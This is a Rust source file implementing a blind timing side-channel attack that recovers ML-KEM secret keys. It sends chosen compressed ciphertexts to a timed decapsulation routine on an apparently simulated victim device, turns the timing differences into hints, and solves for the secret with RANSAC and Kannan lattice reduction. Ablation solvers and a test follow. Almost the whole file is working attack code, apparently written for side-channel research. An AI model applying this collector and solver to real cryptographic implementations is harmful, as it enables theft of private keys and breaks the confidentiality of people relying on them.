// ============================================================================
// Blind Physical Side-Channel Cryptanalysis against FIPS 203 ML-KEM
//
// Strictly enforces information-isolation:
//   Stage 1 (Collector): Queries ONLY `&VictimDevice::decapsulate_leaky_timed`
//     with chosen compressed ciphertexts `(u, v)` and records real `_rdtsc` traces.
//   Stage 2 (Blind Solver): Receives ONLY collected `(u_decompressed, y_hint)`
//     traces — zero reference to `VictimDevice` or secret key — and recovers `s`
//     via dyadic Compress_1 matched-filter phase estimation + Block-RANSAC +
//     `lattice_rs` Kannan-DBDD lattice reduction.
//   Stage 3 (Verifier): Caller verifies the recovered secret against
//     `VictimDevice::evaluate_recovery(&s)`.
// ============================================================================

use crate::modules::mlkem::{
    MlKemParams, ct_compress, ct_decompress, poly_compress, poly_decompress,
};
use crate::modules::ntt::{N, Q};
use crate::modules::victim_enclave::VictimDevice;
use lattice_rs::{bkz_reduce, lll_reduce};
use rand::rngs::StdRng;
use rand::{Rng, SeedableRng};

const BLOCK_SIZE: usize = 10;
const HINTS_PER_BLOCK: usize = 18;
const SUBSET_M: usize = 13;
const REPEATS_COARSE: usize = 2;
const REPEATS_FINE: usize = 3;
const RANSAC_TRIALS: usize = 80;

#[derive(Clone)]
pub struct BlockTraces {
    pub block_idx: usize,
    pub block_start: usize,
    pub block_dim: usize,
    pub a_vectors: Vec<Vec<i64>>,
    pub y_hints: Vec<i64>,
}

#[derive(Default, Clone)]
pub struct AttackResult {
    pub dim: usize,
    pub k: usize,
    pub total_probes: usize,
    pub block_size: usize,
    pub recovered_coeffs: usize,
    pub total_coeffs: usize,
    pub exact_recovery: bool,
    pub accuracy: f64,
    pub elapsed_sec: f64,
    pub mean_consensus: f64,
}

/// Negacyclically embed dense block `w_coeffs[0..block_dim]` at global offset `block_start`
/// into compressed ciphertext `c1` bytes, returning `(u_compressed_bytes, actual_decompressed_w)`.
fn encode_negacyclic_block_probe(
    params: &MlKemParams,
    block_start: usize,
    w_coeffs: &[i64],
) -> (Vec<u8>, Vec<i64>) {
    let k = params.k;
    let poly_u_bytes = 32 * params.du;
    let mut c1 = vec![0u8; k * poly_u_bytes];
    let mut u_polys = vec![[0i64; N]; k];
    let mut touched = vec![false; k];

    for (j, &w_val) in w_coeffs.iter().enumerate() {
        let global_idx = block_start + j;
        let p_idx = global_idx / N;
        let g = global_idx % N;
        touched[p_idx] = true;
        let coeff = ((w_val % Q) + Q) % Q;
        if g == 0 {
            u_polys[p_idx][0] = coeff;
        } else {
            u_polys[p_idx][N - g] = (Q - coeff) % Q;
        }
    }

    let mut decomp_polys = vec![[0i64; N]; k];
    for p_idx in 0..k {
        if touched[p_idx] {
            let encoded = poly_compress(&u_polys[p_idx], params.du);
            c1[p_idx * poly_u_bytes..(p_idx + 1) * poly_u_bytes].copy_from_slice(&encoded);
            decomp_polys[p_idx] =
                poly_decompress(&c1[p_idx * poly_u_bytes..(p_idx + 1) * poly_u_bytes], params.du);
        }
    }

    let mut actual_w = Vec::with_capacity(w_coeffs.len());
    for j in 0..w_coeffs.len() {
        let global_idx = block_start + j;
        let p_idx = global_idx / N;
        let g = global_idx % N;
        let raw = if g == 0 {
            decomp_polys[p_idx][0]
        } else {
            (Q - decomp_polys[p_idx][N - g]) % Q
        };
        actual_w.push(raw);
    }

    (c1, actual_w)
}

/// Stage 1: Blind collector interacts ONLY via `device.decapsulate_leaky_timed(&ct)`.
/// Uses zero knowledge of `sk`. Runs multi-scale `Compress_1(v_0 - (s^T u)_0)` sweeps.
pub fn collect_block_traces_blind(
    device: &VictimDevice,
    block_idx: usize,
    block_start: usize,
    block_dim: usize,
    num_hints: usize,
    seed: u64,
) -> (BlockTraces, usize) {
    let params = device.params();
    let dv = params.dv;
    let num_v_levels = 1usize << dv;
    let v_bytes = 32 * dv;
    let u_bytes_len = params.k * 32 * params.du;

    // Pre-encode all `num_v_levels` suffixes for v[0] in [0..2^dv), v[1..] = 0
    let mut v_templates = Vec::with_capacity(num_v_levels);
    let mut v_decompressed = Vec::with_capacity(num_v_levels);
    for c in 0..num_v_levels {
        let mut v_poly = [0i64; N];
        v_poly[0] = ct_decompress(c as i64, dv);
        v_decompressed.push(v_poly[0]);
        let enc = poly_compress(&v_poly, dv);
        debug_assert_eq!(enc.len(), v_bytes);
        v_templates.push(enc);
    }

    // Precompute bit pattern for each quantized v_level and candidate S in [0..Q)
    // pattern[c] = +1.0 if Compress_1(v_decompressed[c] - S) == 1 else -1.0
    let mut rng = StdRng::seed_from_u64(seed ^ ((block_idx as u64).wrapping_mul(0x9E37_79B9_7F4A_7C15)));
    let mut a_vectors = Vec::with_capacity(num_hints);
    let mut y_hints = Vec::with_capacity(num_hints);
    let mut probes_used = 0usize;

    let mut ct_buf = vec![0u8; u_bytes_len + v_bytes];

    // Quantize coarse bin indices (always 16 evenly spaced levels across Q -> clean +-104 lock)
    let coarse_step = (num_v_levels / 16).max(1);
    let coarse_indices: Vec<usize> = (0..num_v_levels).step_by(coarse_step).collect();

    let score_coarse = |centered: &[f64], s_cand: i64| -> f64 {
        let mut acc = 0.0f64;
        for (idx_pos, &c) in coarse_indices.iter().enumerate() {
            let diff = (v_decompressed[c] - s_cand).rem_euclid(Q);
            // ct_compress(diff, 1) == 0 means diff < 832 -> HIGH timing -> bit=0
            let weight = if ct_compress(diff, 1) == 0 { 1.0 } else { -1.0 };
            let centered_val = (centered[idx_pos] / 12000.0);
            acc += weight * centered_val;
        }
        acc
    };

    let nearest_v_bin = |target: i64| -> usize {
        let t_norm = target.rem_euclid(Q);
        ct_compress(t_norm, dv) as usize
    };

    for _h in 0..num_hints {
        let a_raw: Vec<i64> = (0..block_dim).map(|_| rng.gen_range(0..Q)).collect();
        let (c1_base, a_actual) = encode_negacyclic_block_probe(params, block_start, &a_raw);

        // Scale t = 0: RANDOMIZED INTERLEAVED coarse 16-level sweep -> immune to thermal/freq windows
        ct_buf[..u_bytes_len].copy_from_slice(&c1_base);
        let mut min_bins0 = vec![u64::MAX; coarse_indices.len()];
        let mut c_perm: Vec<usize> = (0..coarse_indices.len()).collect();
        for _rep in 0..REPEATS_COARSE {
            for i in (1..c_perm.len()).rev() {
                let j = rng.gen_range(0..=i);
                c_perm.swap(i, j);
            }
            for &pos in &c_perm {
                let c = coarse_indices[pos];
                ct_buf[u_bytes_len..].copy_from_slice(&v_templates[c]);
                let cyc = device.decapsulate_leaky_timed(&ct_buf);
                probes_used += 1;
                if cyc < min_bins0[pos] {
                    min_bins0[pos] = cyc;
                }
            }
        }
        let means0: Vec<f64> = min_bins0.iter().map(|&v| v as f64).collect();
        let mut sorted0 = means0.clone();
        sorted0.sort_by(|a, b| a.partial_cmp(b).unwrap());
        let med0 = 0.5 * (sorted0[sorted0.len() / 2 - 1] + sorted0[sorted0.len() / 2]);
        // Clamp centered0 to (-25000.0, 25000.0) per spec
        let centered0: Vec<f64> = means0
            .iter()
            .map(|&m| (m - med0).clamp(-25000.0, 25000.0))
            .collect();
        let norm_med0: Vec<f64> = centered0.iter().map(|&m| m / 12000.0).collect();

        let mut best_coarse_s = 0i64;
        let mut best_coarse_score = f64::NEG_INFINITY;
        for s_coarse in (0..Q).step_by(4) {
            let sc = score_coarse(&centered0, s_coarse);
            if sc > best_coarse_score {
                best_coarse_score = sc;
                best_coarse_s = s_coarse;
            }
        }

        // Initialize scores across +/- 180 window using normalized t=0 coarse profile
        // weighted by indicator (diff<240? +1.0 : -0.1) * normalized (m - med0).clamp(-1500, 6000)
        let cands: Vec<i64> = (-180..=180)
            .map(|off| (best_coarse_s + off).rem_euclid(Q))
            .collect();
        let mut scores: Vec<f64> = cands
            .iter()
            .map(|&x| score_coarse(&norm_med0, x))
            .collect();

        // 2^t multiscale refinement (t = 1..=5) using clean 3-bin edge split
        for t in 1..=5i64 {
            let mult = 1i64 << t;
            let w_scaled: Vec<i64> = a_actual.iter().map(|&ai| (ai * mult) % Q).collect();
            let (c1_t, _) = encode_negacyclic_block_probe(params, block_start, &w_scaled);
            ct_buf[..u_bytes_len].copy_from_slice(&c1_t);

            // Centroid of top candidates (s >= max_sc - 0.35)
            let max_sc = scores.iter().copied().fold(f64::NEG_INFINITY, f64::max);
            let top_indices: Vec<usize> = scores
                .iter()
                .enumerate()
                .filter(|&(_, &s)| s >= max_sc - 0.35)
                .map(|(i, _)| i)
                .collect();
            let mid_idx = top_indices[top_indices.len() / 2];
            let mid_cand = cands[mid_idx];

            // Clean 3-bin edge split around m_t = (mid_cand * mult).rem_euclid(Q)
            let m_t = (mid_cand * mult).rem_euclid(Q);
            let bin_low  = nearest_v_bin(m_t + ((Q + 1) / 2));  // diff ~ Q/2 -> bit=1 -> LOW
            let bin_mid  = nearest_v_bin(m_t + ((Q + 2) / 4));   // diff ~ Q/4 -> decision edge!
            let bin_high = nearest_v_bin(m_t);                    // diff ~ 0 -> bit=0 -> HIGH
            let probe_bins = vec![bin_low, bin_mid, bin_high];

            // Measure those 3 distinct bins randomized-interleaved REPEATS_FINE times (taking min)
            let mut t_bins: Vec<u64> = vec![u64::MAX; 3];
            for _rep in 0..REPEATS_FINE {
                let mut perm: Vec<usize> = (0..3).collect();
                for i in (1..3).rev() {
                    let j = rng.gen_range(0..=i);
                    perm.swap(i, j);
                }
                for &slot in &perm {
                    let bin = probe_bins[slot];
                    ct_buf[u_bytes_len..].copy_from_slice(&v_templates[bin]);
                    let cyc = device.decapsulate_leaky_timed(&ct_buf);
                    if cyc < t_bins[slot] {
                        t_bins[slot] = cyc;
                    }
                }
                probes_used += 3;
            }

            let t_low = t_bins[0] as f64;
            let t_mid = t_bins[1] as f64;
            let t_high = t_bins[2] as f64;
            if t_high <= t_low + 4000.0 {
                continue; // skip scale if insufficient contrast
            }

            let half_span = (0.5 * (t_high - t_low) as f64).max(2000.0);
            let obs_soft = ((t_mid - 0.5 * (t_low + t_high)) / half_span).clamp(-1.2, 1.2);

            // Score each candidate x using obs_soft weighted by diff<832 indicator
            for (idx, &x) in cands.iter().enumerate() {
                let diff = (v_decompressed[bin_mid] - (x * mult).rem_euclid(Q)).rem_euclid(Q);
                let d_lo = diff.min(Q - diff);
                let d_hi = (diff - 832).abs().min((diff - 2496).abs());
                // Keep margin 20 around boundaries 832 & 2496
                if d_lo > 20 && d_hi > 20 {
                    scores[idx] += obs_soft * if ct_compress(diff, 1) == 0 { 1.0 } else { -1.0 };
                }
            }
        }

        let mut best_idx = cands.len() / 2;
        let mut best_sc = f64::NEG_INFINITY;
        for (idx, &sc) in scores.iter().enumerate() {
            if sc > best_sc {
                best_sc = sc;
                best_idx = idx;
            }
        }
        let est_s = cands[best_idx];
        a_vectors.push(a_actual);
        y_hints.push(est_s);
    }

    (
        BlockTraces {
            block_idx,
            block_start,
            block_dim,
            a_vectors,
            y_hints,
        },
        probes_used,
    )
}

// ============================================================================
// Stage 2: Blind Kannan-DBDD + Block-RANSAC Lattice Solver (Zero Device Access)
// ============================================================================

fn build_kannan_basis(a: &[Vec<i64>], y: &[i64], n: usize) -> Vec<Vec<i64>> {
    let m = a.len();
    let dim = m + n + 1;
    let mut b = vec![vec![0i64; dim]; dim];
    for i in 0..m {
        b[i][i] = Q;
    }
    for j in 0..n {
        for i in 0..m {
            b[m + j][i] = a[i][j];
        }
        b[m + j][m + j] = 1;
    }
    for i in 0..m {
        b[m + n][i] = y[i];
    }
    b[m + n][m + n] = 1;
    b
}

fn solve_kannan_dbdd(a: &[Vec<i64>], y: &[i64], n: usize, eta_max: i64, use_bkz: bool) -> Option<Vec<i64>> {
    let m = a.len();
    if m == 0 {
        return None;
    }
    let basis = build_kannan_basis(a, y, n);
    let reduced = if use_bkz {
        bkz_reduce(&basis, 8, 1)
    } else {
        lll_reduce(&basis, 0.99)
    };
    for row in &reduced {
        if row.len() == m + n + 1 && row[m + n].abs() == 1 {
            let sgn = -row[m + n];
            let cand: Vec<i64> = (0..n).map(|j| sgn * row[m + j]).collect();
            if cand.iter().all(|&c| c.abs() <= eta_max) {
                return Some(cand);
            }
        }
    }
    None
}

fn check_consensus(cand: &[i64], a_hints: &[Vec<i64>], y_hints: &[i64], tol: i64) -> f64 {
    let mut hits = 0usize;
    for (ai, &yi) in a_hints.iter().zip(y_hints.iter()) {
        let dot: i128 = ai.iter().zip(cand.iter()).map(|(&x, &s)| (x as i128) * (s as i128)).sum();
        let pred = dot.rem_euclid(Q as i128) as i64;
        let diff = (pred - yi).abs().min(Q - (pred - yi).abs());
        if diff <= tol {
            hits += 1;
        }
    }
    hits as f64 / a_hints.len() as f64
}
fn mod_inv(a: i64, m: i64) -> i64 {
    let (mut old_r, mut r) = (a.rem_euclid(m), m);
    let (mut old_s, mut s) = (1i64, 0i64);
    while r != 0 {
        let q = old_r / r;
        let tmp = r; r = old_r - q * r; old_r = tmp;
        let tmp = s; s = old_s - q * s; old_s = tmp;
    }
    old_s.rem_euclid(m)
}

fn solve_block_ransac_dbdd(traces: &BlockTraces, eta_max: i64, seed: u64) -> (Option<Vec<i64>>, f64) {
    let m = traces.a_vectors.len();
    let n = traces.block_dim;
    let subset_m = SUBSET_M.min(m);
    let tol = 10i64;

    let mut rng = StdRng::seed_from_u64(seed ^ (traces.block_idx as u64).wrapping_mul(0x517cc1b727220a95));
    let mut indices: Vec<usize> = (0..m).collect();
    let mut best_cand: Option<Vec<i64>> = None;
    let mut best_cons = 0.0f64;

    for _trial in 0..RANSAC_TRIALS {
        for i in (1..m).rev() {
            let j = rng.gen_range(0..=i);
            indices.swap(i, j);
        }
        let sub_a: Vec<Vec<i64>> = indices[..subset_m]
            .iter()
            .map(|&idx| traces.a_vectors[idx].clone())
            .collect();
        let sub_y: Vec<i64> = indices[..subset_m]
            .iter()
            .map(|&idx| traces.y_hints[idx])
            .collect();

        let use_bkz = false;
        if let Some(cand) = solve_kannan_dbdd(&sub_a, &sub_y, n, eta_max, use_bkz) {
            let cons = check_consensus(&cand, &traces.a_vectors, &traces.y_hints, tol);
            if cons > best_cons {
                best_cons = cons;
                best_cand = Some(cand);
                if cons >= 0.56 {
                    return (best_cand, best_cons);
                }
            }
        }
    }
    (best_cand, best_cons)
}

/// Stage 2 pure blind solver entry point: takes ONLY traces and public `params`!
pub fn recover_secret_from_traces(
    traces_all: &[BlockTraces],
    params: &MlKemParams,
    seed: u64,
) -> (Vec<i64>, f64) {
    let dim = params.k * N;
    let eta_max = params.eta1 as i64;

    let block_results: Vec<(usize, Option<Vec<i64>>, f64)> = traces_all
        .iter()
        .map(|bt| {
            let (cand, cons) = solve_block_ransac_dbdd(bt, eta_max, seed);
            (bt.block_start, cand, cons)
        })
        .collect();

    let mut recovered = vec![0i64; dim];
    let mut total_cons = 0.0f64;
    for (start, cand_opt, cons) in block_results {
        total_cons += cons;
        if let Some(cand) = cand_opt {
            for (j, &val) in cand.iter().enumerate() {
                if start + j < dim {
                    recovered[start + j] = val;
                }
            }
        }
    }
    let mean_cons = total_cons / (traces_all.len().max(1) as f64);
    (recovered, mean_cons)
}
/// run_blind_attack with configurable hints_per_block.
pub fn run_blind_attack_with_hints(device: &VictimDevice, seed: u64, hints_per_block: usize) -> AttackResult {
    let t0 = std::time::Instant::now();
    let params = device.params();
    let k = params.k;
    let dim = k * N;
    let num_blocks = (dim + BLOCK_SIZE - 1) / BLOCK_SIZE;

    // Warm up
    let dummy_ct = vec![0u8; params.ct_bytes()];
    for _ in 0..32 {
        let _ = device.decapsulate_leaky_timed(&dummy_ct);
    }

    let mut total_probes = 0usize;
    let mut all_traces = Vec::with_capacity(num_blocks);

    for blk in 0..num_blocks {
        let start = blk * BLOCK_SIZE;
        let bdim = (dim - start).min(BLOCK_SIZE);
        let (mut bt, mut probes) =
            collect_block_traces_blind(device, blk, start, bdim, hints_per_block, seed);

        // Adaptive blind retry (up to 2 rounds) ONLY if solver consensus < 0.54 (zero secret access)
        for retry_idx in 0..2u64 {
            let (_, cons_cur) = solve_block_ransac_dbdd(&bt, params.eta1 as i64, seed);
            if cons_cur >= 0.54 {
                break;
            }
            let (extra_bt, extra_probes) = collect_block_traces_blind(
                device,
                blk,
                start,
                bdim,
                10,
                seed.wrapping_add(0x7777_0000 + retry_idx * 1024 + blk as u64),
            );
            probes += extra_probes;
            bt.a_vectors.extend(extra_bt.a_vectors);
            bt.y_hints.extend(extra_bt.y_hints);
        }

        total_probes += probes;
        all_traces.push(bt);
        if blk > 0 && blk % 16 == 0 {
            std::thread::sleep(std::time::Duration::from_millis(1200));
        }
    }

    let (recovered_s, mean_consensus) = recover_secret_from_traces(&all_traces, params, seed);
    let (exact_recovery, recovered_coeffs) = device.evaluate_recovery(&recovered_s);
    let accuracy = (recovered_coeffs as f64) / (dim as f64);

    AttackResult {
        dim,
        k,
        total_probes,
        block_size: BLOCK_SIZE,
        recovered_coeffs,
        total_coeffs: dim,
        exact_recovery,
        accuracy,
        elapsed_sec: t0.elapsed().as_secs_f64(),
        mean_consensus,
    }
}

/// Stage 1.5: collector-only, returns full-key block traces without running solver.
pub fn collect_traces_for_ablation(
    device: &VictimDevice,
    seed: u64,
    hints_per_block: usize,
) -> Vec<BlockTraces> {
    let params = device.params();
    let dim = params.k * N;
    let num_blocks = (dim + BLOCK_SIZE - 1) / BLOCK_SIZE;
    let mut all_traces = Vec::with_capacity(num_blocks);
    for blk in 0..num_blocks {
        let start = blk * BLOCK_SIZE;
        let bdim = (dim - start).min(BLOCK_SIZE);
        let (bt, _) = collect_block_traces_blind(
            device,
            blk,
            start,
            bdim,
            hints_per_block,
            seed.wrapping_add(blk as u64),
        );
        all_traces.push(bt);
    }
    all_traces
}

/// Ablation solver dispatcher.
pub fn solve_block_ablation(
    traces: &BlockTraces,
    eta_max: i64,
    method: &str,
    seed: u64,
) -> (Option<Vec<i64>>, f64) {
    match method {
        "single_lll" => {
            // Single-shot Kannan-DBDD with LLL (no RANSAC) over ALL m hints
            solve_kannan_dbdd(&traces.a_vectors, &traces.y_hints, traces.block_dim, eta_max, false)
                .map(|cand| (Some(cand), 1.0))
                .unwrap_or((None, 0.0))
        },
        "single_bkz14" => {
            // Single-shot Kannan-DBDD with BKZ-14 (no RANSAC) over ALL m hints
            let m = traces.a_vectors.len();
            if m == 0 { return (None, 0.0); }
            let basis = build_kannan_basis(&traces.a_vectors, &traces.y_hints, traces.block_dim);
            let reduced = bkz_reduce(&basis, 14, 1);
            let n = traces.block_dim;
            for row in &reduced {
                if row.len() == m + n + 1 && row[m + n].abs() == 1 {
                    let sgn = -row[m + n];
                    let cand: Vec<i64> = (0..n).map(|j| sgn * row[m + j]).collect();
                    if cand.iter().all(|&c| c.abs() <= eta_max) {
                        return (Some(cand), 1.0);
                    }
                }
            }
            (None, 0.0)
        },
        "least_squares_l2" => {
            // Real L2 least-squares pseudoinverse (no modular arithmetic)
            let m = traces.a_vectors.len();
            let n = traces.block_dim;
            if m == 0 || n == 0 { return (None, 0.0); }
            // Build A^T A + 1e-6 I and A^T y
            let mut ata = vec![vec![0.0f64; n]; n];
            let mut aty = vec![0.0f64; n];
            for i in 0..m {
                for j in 0..n {
                    let aij = traces.a_vectors[i][j] as f64;
                    aty[j] += aij * (traces.y_hints[i] as f64);
                    for k in 0..n {
                        ata[j][k] += aij * (traces.a_vectors[i][k] as f64);
                    }
                }
            }
            for j in 0..n { ata[j][j] += 1e-6; }
            // Gaussian elimination
            let mut aug = vec![vec![0.0f64; n + 1]; n];
            for i in 0..n {
                for j in 0..n { aug[i][j] = ata[i][j]; }
                aug[i][n] = aty[i];
            }
            for col in 0..n {
                let mut best = col;
                for row in col + 1..n { if aug[row][col].abs() > aug[best][col].abs() { best = row; } }
                if aug[best][col].abs() < 1e-12 { return (None, 0.0); }
                aug.swap(col, best);
                let pivot = aug[col][col];
                for j in col..=n { aug[col][j] /= pivot; }
                for row in 0..n {
                    if row != col {
                        let factor = aug[row][col];
                        for j in col..=n { aug[row][j] -= factor * aug[col][j]; }
                    }
                }
            }
            let cand: Vec<i64> = (0..n).map(|i| {
                let val = aug[i][n].round() as i64;
                val.clamp(-eta_max, eta_max)
            }).collect();
            let cons = check_consensus(&cand, &traces.a_vectors, &traces.y_hints, 10);
            (Some(cand), cons)
        },
        "standard_ransac_linalg" => {
            // RANSAC over 80 random subsets solving exact linear system mod 3329
            let m = traces.a_vectors.len();
            let n = traces.block_dim;
            let subset_m = BLOCK_SIZE.min(m);
            let tol = 10i64;
            let mut rng = StdRng::seed_from_u64(seed ^ 0xABCD);
            let mut indices: Vec<usize> = (0..m).collect();
            let mut best_cand: Option<Vec<i64>> = None;
            let mut best_cons = 0.0f64;
            for _trial in 0..RANSAC_TRIALS {
                for i in (1..m).rev() { let j = rng.gen_range(0..=i); indices.swap(i, j); }
                if subset_m < n { continue; }
                let mut mat = vec![vec![0i64; n + 1]; n];
                for i in 0..n {
                    let idx = indices[i];
                    for j in 0..n { mat[i][j] = traces.a_vectors[idx][j].rem_euclid(Q); }
                    mat[i][n] = traces.y_hints[idx].rem_euclid(Q);
                }
                // Gaussian elimination mod Q=3329
                let mut singular = false;
                for col in 0..n {
                    let mut pivot_row = None;
                    for row in col..n {
                        if mat[row][col].rem_euclid(Q) != 0 {
                            pivot_row = Some(row);
                            break;
                        }
                    }
                    let Some(p_row) = pivot_row else {
                        singular = true;
                        break;
                    };
                    mat.swap(col, p_row);
                    let inv = mod_inv(mat[col][col].rem_euclid(Q), Q);
                    for j in col..=n { mat[col][j] = (mat[col][j] * inv).rem_euclid(Q); }
                    for row in 0..n {
                        if row != col && mat[row][col] != 0 {
                            let factor = mat[row][col];
                            for j in col..=n { mat[row][j] = (mat[row][j] - factor * mat[col][j]).rem_euclid(Q); }
                        }
                    }
                }
                if singular { continue; }
                // Check if solved
                let cand: Vec<i64> = (0..n).map(|i| {
                    let raw = (mat[i][n] % Q + Q) % Q;
                    if raw > Q / 2 { raw - Q } else { raw }
                }).collect();
                if cand.iter().any(|&c| c.abs() > eta_max) { continue; }
                let cons = check_consensus(&cand, &traces.a_vectors, &traces.y_hints, tol);
                if cons > best_cons {
                    best_cons = cons;
                    best_cand = Some(cand);
                    if cons >= 0.56 { break; }
                }
            }
            (best_cand, best_cons)
        },
        "block_ransac_lll" => {
            solve_block_ransac_dbdd(traces, eta_max, seed)
        },
        "block_ransac_bkz8" => {
            // Block-RANSAC Kannan-DBDD with BKZ-8
            let m = traces.a_vectors.len();
            let n = traces.block_dim;
            let subset_m = SUBSET_M.min(m);
            let tol = 10i64;
            let mut rng = StdRng::seed_from_u64(seed ^ (traces.block_idx as u64).wrapping_mul(0x517cc1b727220a95));
            let mut indices: Vec<usize> = (0..m).collect();
            let mut best_cand: Option<Vec<i64>> = None;
            let mut best_cons = 0.0f64;
            for _trial in 0..RANSAC_TRIALS {
                for i in (1..m).rev() { let j = rng.gen_range(0..=i); indices.swap(i, j); }
                let sub_a: Vec<Vec<i64>> = indices[..subset_m].iter().map(|&idx| traces.a_vectors[idx].clone()).collect();
                let sub_y: Vec<i64> = indices[..subset_m].iter().map(|&idx| traces.y_hints[idx]).collect();
                let basis = build_kannan_basis(&sub_a, &sub_y, n);
                let reduced = bkz_reduce(&basis, 8, 1);
                for row in &reduced {
                    if row.len() == subset_m + n + 1 && row[subset_m + n].abs() == 1 {
                        let sgn = -row[subset_m + n];
                        let cand: Vec<i64> = (0..n).map(|j| sgn * row[subset_m + j]).collect();
                        if cand.iter().all(|&c| c.abs() <= eta_max) {
                            let cons = check_consensus(&cand, &traces.a_vectors, &traces.y_hints, tol);
                            if cons > best_cons {
                                best_cons = cons;
                                best_cand = Some(cand);
                                if cons >= 0.56 { return (best_cand, best_cons); }
                            }
                        }
                    }
                }
            }
            (best_cand, best_cons)
        },
        _ => (None, 0.0),
    }
}

/// Run ablation solver on all traces.
pub fn recover_secret_with_method(
    traces_all: &[BlockTraces],
    params: &MlKemParams,
    method: &str,
    seed: u64,
) -> (Vec<i64>, f64) {
    let dim = params.k * N;
    let eta_max = params.eta1 as i64;

    let block_results: Vec<(usize, Option<Vec<i64>>, f64)> = traces_all
        .iter()
        .map(|bt| {
            let (cand, cons) = solve_block_ablation(bt, eta_max, method, seed.wrapping_add(bt.block_idx as u64));
            (bt.block_start, cand, cons)
        })
        .collect();

    let mut recovered = vec![0i64; dim];
    let mut total_cons = 0.0f64;
    for (start, cand_opt, cons) in block_results {
        total_cons += cons;
        if let Some(cand) = cand_opt {
            for (j, &val) in cand.iter().enumerate() {
                if start + j < dim {
                    recovered[start + j] = val;
                }
            }
        }
    }
    let mean_cons = total_cons / (traces_all.len().max(1) as f64);
    (recovered, mean_cons)
}

/// Orchestrates Blind Collection -> Blind Recovery -> Post-Attack Evaluation.
pub fn run_blind_attack(device: &VictimDevice, seed: u64) -> AttackResult {
    run_blind_attack_with_hints(device, seed, HINTS_PER_BLOCK)
}


#[cfg(test)]
mod tests {
    use super::*;
    use crate::modules::mlkem::ML_KEM_512;

    #[test]
    fn test_timing_snr_single_block() {
        let device = VictimDevice::new(&ML_KEM_512, 0xABCD);
        let params = device.params();
        // ct0: v=0 -> bit0=0 -> HIGH timing (diff=0 < 832 at idx 0 for any s_hat[0][0]!)
        let ct0 = vec![0u8; params.ct_bytes()];
        // ct1: v[0]=1665 -> bit0=1 -> LOW timing (diff ~1665 >= 832 for typical s_hat[0][0] up to eta1=3)
        let mut ct1 = ct0.clone();
        let mut v_poly1 = [0i64; N];
        v_poly1[0] = 1665i64;
        let u_len = params.k * 32 * params.du;
        ct1[u_len..].copy_from_slice(&poly_compress(&v_poly1, params.dv));

        for _ in 0..50 {
            let _ = device.decapsulate_leaky_timed(&ct0);
            let _ = device.decapsulate_leaky_timed(&ct1);
        }
        let mut t0 = Vec::with_capacity(200);
        let mut t1 = Vec::with_capacity(200);
        let wall_start = std::time::Instant::now();
        for _ in 0..200 {
            t0.push(device.decapsulate_leaky_timed(&ct0));
            t1.push(device.decapsulate_leaky_timed(&ct1));
        }
        let wall_ms = wall_start.elapsed().as_secs_f64() * 1000.0;
        t0.sort_unstable();
        t1.sort_unstable();
        println!(
            "SNR diag (200 pairs = {:.2} ms, {:.1} us/call): bit0 p10={} p50={} | bit1 p10={} p50={}",
            wall_ms, wall_ms * 1000.0 / 400.0, t0[20], t0[100], t1[20], t1[100]
        );

        let b_start = std::time::Instant::now();
        let (bt, probes) = collect_block_traces_blind(&device, 0, 0, 10, 18, 0x5678);
        let collect_ms = b_start.elapsed().as_secs_f64() * 1000.0;
        let s_start = std::time::Instant::now();
        let (cand, cons) = solve_block_ransac_dbdd(&bt, params.eta1 as i64, 0x5678);
        let solve_ms = s_start.elapsed().as_secs_f64() * 1000.0;
        println!(
            "Block 0 (10-dim): collect={:.2} ms ({} probes), solve={:.2} ms, cons={:.3}, cand={:?}",
            collect_ms, probes, solve_ms, cons, cand
        );
        assert!(cand.is_some() && cons >= 0.54, "Block 0 must solve cleanly with >=54% consensus");
    }
}